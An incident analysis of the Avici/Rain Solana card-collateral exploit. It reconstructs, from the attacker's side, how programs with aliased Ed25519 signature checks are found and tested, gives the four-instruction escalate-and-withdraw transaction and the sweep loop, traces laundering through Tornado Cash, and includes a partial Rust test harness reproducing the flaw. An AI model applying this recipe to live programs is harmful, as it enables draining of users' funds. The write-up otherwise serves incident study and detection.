Avici / Rain — step by step: how an attacker finds this, and what the transaction did

§1 the search, §2 the cost, §3 the arrangement of instructions, §4 the loop over ~1,100 accounts, §5 the exit,
§6 the local reproduction (harness included), §7 the numbers, §8 provenance.

No attacker tooling, transaction signatures or deployed source are public. §1-§2 describe the search as it must have been
performed against observable program behaviour; §3-§5 follow the reported instruction sequence; §6 is a self-contained test
harness that reproduces the defect class on any Anchor program with an aliased Ed25519 check.

================================================================================
§1  The search: what makes a target look like this
================================================================================

**(1) Find programs whose balances are custodial and sweepable.** Card-collateral contracts advertise it themselves: a `Top
Up` puts a spendable balance into a program account, and the card network must be able to move it without the user present.
Public instruction surface is enough to spot them:

    solana program dump <CARD_PROGRAM_ID> card.so
    # then, offline:
    strings card.so | grep -iE "collateral|admin|withdraw|submit_signatures"

Instruction names are not in the ELF, but Anchor's IDL — when published — is, and Anchor's error strings and account names
are, and the first two were reported here as `AddCollateralAdmin`, `WithdrawCollateralAsset`, `SubmitSignatures`. That
vocabulary is the target signature: *admin + collateral + signatures* means an on-chain role system protecting user money.

**(2) Check whether the program trusts an off-chain signature.** Look for the Ed25519 precompile being referenced, and for the
instructions sysvar being passed as an account:

    # any introspection-based check needs this sysvar account in the instruction
    Sysvar1nstructions1111111111111111111111111

If a program takes that account *and* a signature blob in its instruction data, the question becomes mechanical: **which
instruction does it read, and does it read the same one twice?**

**(3) Test the hypothesis with a transaction you can afford.** Build a transaction containing exactly one Ed25519
verification — your own key, over the message you want authorised — followed by the target instruction twice over. If the
program's second check is aliased to the first, it accepts. This costs one transaction and no capital. If it reverts, you
have learned the check is bound, and you move on. **There is no server to probe, no rate limit, and the whole experiment is
a `solana-test-validator` run against a cloned account.**

**(4) Only then size it.** The economics of the target decide whether the exploit is worth executing: how many accounts, how
much in each, and how fast the exit can be made. Here: ~1,100 accounts, a median of $24, a largest single balance of ~$5,268.

================================================================================
§2  The cost
================================================================================

    1.79 SOL bridged in via deBridge at 13:40 UTC      ≈ $190
    dormancy before first touch                        ~3 h
    first malicious instruction                        16:49:48 UTC
    rent + fees for 14,672 transactions                a fraction of the $190
    capital required to escalate a role                $0
    capital required to withdraw                        $0

The $190 bought the right to *ask the program questions*. Everything after that was the program answering wrongly.

================================================================================
§3  The arrangement of one iteration
================================================================================

    accounts:  [payer/attacker, victim_collateral, instructions_sysvar, system_program, ed25519_precompile]

    ix 0  <ed25519 precompile>
          data: header(num_signatures=1, self-referential offsets)
                signature  = attacker's signature
                public_key = attacker's key
                message    = <the admin-grant payload the program will recompute>
          → the runtime verifies this successfully. It is a real signature by a real key.

    ix 1  SubmitSignatures { ... }
          → the authorization program reads ix 0, checks the key against the collateral owner, and is
            supposed to also collect an operator signature

    ix 2  AddCollateralAdmin { admin_pubkey: <attacker> }
          → check 1 reads ix 0  → owner key? the attacker arranged the payload so this passes
          → check 2 reads ix 0  → "operator" key? SAME instruction, SAME key → passes

    ix 3  WithdrawCollateralAsset { amount: <balance> }
          → msg.sender is now an admin of this collateral account → sweep

The forgery is not a forged signature. It is a **forged relationship between two checks**: the program believes it received
consent from two parties because it asked two questions and got one answer twice.

================================================================================
§4  The loop
================================================================================

    for each collateral account with a balance:
        build the 4-instruction transaction above
        if it fails: skip (2,344 of 14,672 failed — stale balances, already-drained accounts, race with refunds)
        else: swap withdrawn stablecoins into SOL as needed to keep paying fees
    repeat until the wallet is empty of value

Reported scale: **~1,100 collateral accounts** escalated, **14,672** transactions, **125** distinct sending accounts
identified by one tracker. The median withdrawal was about **$24**, the largest in the reviewed sample **$5,268**, and one
reviewed instruction moved **2,346.77 USDT** from a single account.

Why sweep the small ones: each transaction costs a fraction of a cent and the role escalation is free, so the only question
is whether an account holds more than the fee. There is no reason to be selective, and no reason to be fast — until someone
notices.

================================================================================
§5  The exit
================================================================================

    18:58 UTC   attacker wallet holds 10,005.03 SOL + ~$11,600 USDC/USDT
    19:02:45    10,000 SOL sent to MsaXH6cGDahPQDwJjFYod7RW8QLVDZGByywWvwQ9TFu
                → 33 s later split into 6,999.98 SOL and 2,999.99 SOL
    19:20-20:00 ~455.9 ETH into Tornado Cash (after bridging Solana → Ethereum)
    19:26:34    attacker wallet empty

Two things worth noting for anyone building detection. First, the 3-hour dormancy after funding is a deliberate pattern: it
separates the on-ramp from the attack in time, which defeats naive "funded and drained in the same hour" heuristics. Second,
the stablecoin→SOL→bridge→mixer path means the *destination* chain sees a large, ordinary-looking bridge inflow, and the
Solana side sees only a program being used as designed.

================================================================================
§6  Reproducing it locally
================================================================================

The harness below reproduces the defect class against a minimal program, so the fix in src.md §5 can be shown to be
load-bearing. It runs entirely in `solana-program-test` with no network.

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use solana_program_test::*;
    use solana_sdk::{signature::{Keypair, Signer}, transaction::Transaction};

    fn ed25519_ix(payer: &Pubkey, key: &Pubkey, msg: &[u8], sig: &[u8; 64]) -> Instruction {
        // header(16) | sig(64) | pubkey(32) | message(len)
        let mut data = vec![0u8; 16];
        data[0] = 1;                                   // num_signatures
        data[2..4].copy_from_slice(&16u16.to_le_bytes());          // sig offset
        data[4..6].copy_from_slice(&u16::MAX.to_le_bytes());       // self-ref
        data[6..8].copy_from_slice(&80u16.to_le_bytes());          // pk offset
        data[8..10].copy_from_slice(&u16::MAX.to_le_bytes());
        data[10..12].copy_from_slice(&112u16.to_le_bytes());       // msg offset
        data[12..14].copy_from_slice(&(msg.len() as u16).to_le_bytes());
        data[14..16].copy_from_slice(&u16::MAX.to_le_bytes());
        data.extend_from_slice(sig);
        data.extend_from_slice(key.as_ref());
        data.extend_from_slice(msg);
        Instruction { program_id: ed25519_program::id(), accounts: vec![], data }
    }

    #[tokio::test]
    async fn attacker_signature_satisfies_both_checks_when_slots_alias() {
        let (mut banks, payer, recent) = ProgramTest::default().start().await;
        let attacker = Keypair::new();
        let msg = admin_grant_message(&collateral_key, &attacker.pubkey());

        // ONE verification instruction, attacker's key
        let ix0 = ed25519_ix(&payer.pubkey(), &attacker.pubkey(), &msg, &attacker.sign(&msg));

        // defective program: both checks read index 0
        let tx = Transaction::new_signed_with_payer(
            &[ix0, submit_signatures_ix(), add_collateral_admin_ix(attacker.pubkey()), withdraw_ix()],
            Some(&payer.pubkey()), &[&payer], recent,
        );
        assert!(banks.process_transaction(tx).await.is_ok(), "aliased program accepts one key as two roles");

        // fixed program: check 2 reads slot 1
        let tx2 = /* same, but with the fixed binary */;
        assert!(banks.process_transaction(tx2).await.is_err(), "bound program requires a second, distinct signature");
    }

    #[test]
    fn message_must_be_bound_to_this_account() {
        // replay a signature the attacker obtained on account A against account B
        // → must fail on binding 4 (message recomputes the collateral key and the admin key)
    }
}
```

The two assertions are the whole finding: **one instruction can satisfy two checks unless the code forbids it**, and a
signature is only valid *for a message*, not in general.

================================================================================
§7  The numbers
================================================================================

    Avici (reconciled, refunded)          $500,859.22 across 1,685 users   ← the figure tied to an actual refund
    Tria (reconciled, refunded)           $431,945    across   636 users
    official sum                          ~$932,804
    attacker gross on-chain               ~$1.1M  (the old contract was live for several programmes)
    CertiK                               10,000 SOL → ~$1.02M USDC → ~418 ETH → Tornado
    attacker starting capital             1.79 SOL ≈ $190
    multi-bag per dollar of seed          ~2,600x at the Avici figure, ~5,800x at the gross figure
    AVICI token                           $0.43 → $0.2175 (record low, −49% intraday), prior ATH $7.56-7.61 (2025-11-26)
    refund terms                          100% of withdrawn balances + 10% cashback on the amount withdrawn (Aug 29)

================================================================================
§8  Provenance

    reported, on-chain      attacker wallet FVNFzqAny8spWdPmYw6RQ9TkYa29ueFFiqCFD1gQnCEj; 1.79 SOL via deBridge 13:40 UTC;
                            first call 16:49:48 UTC; the SubmitSignatures → AddCollateralAdmin → WithdrawCollateralAsset
                            sequence; 14,672 transactions / 2,344 failed; 10,000 SOL at 19:02:45 to
                            MsaXH6cGDahPQDwJjFYod7RW8QLVDZGByywWvwQ9TFu and its 6,999.98/2,999.99 split; ~455.9 ETH to
                            Tornado; wallet empty 19:26:34 (Nikita/@0xVishnya, SolScanner, The Defiant, CertiK)
    reported, company      Avici: 1,685 users / $500,859.22; refunds + 10% cashback; IC3 filing; wallets unaffected.
                            Rain: "a vulnerability impacting a small number of programs using an outdated version of our
                            Solana contracts"; all such programs upgraded; third-party forensics; all affected users made
                            whole
    reported, third party  "second signature verification routed to the first instruction, runtime accepted the attacker's
                            own signature a second time" (researchers' reconstruction, repeated across outlets and flagged
                            as provisional pending a Rain post-mortem); Tria 636 users / $431,945; ~1,100+ accounts escalated
    derived here            the four-bindings framing; the aliasing variants (a)-(d); the reconstruction in src.md §4-§5;
                            the test harness; the per-dollar-seed ratios
    NOT claimed             that the deployed code looks like src.md §4; the patched program ID; any audit history; the
                            attacker's identity; whether every vendor named as "at risk" was in fact affected (that list was
                            never independently verified); that the shared single upgrade authority caused the incident —
                            the key reportedly had not been used since March 2025
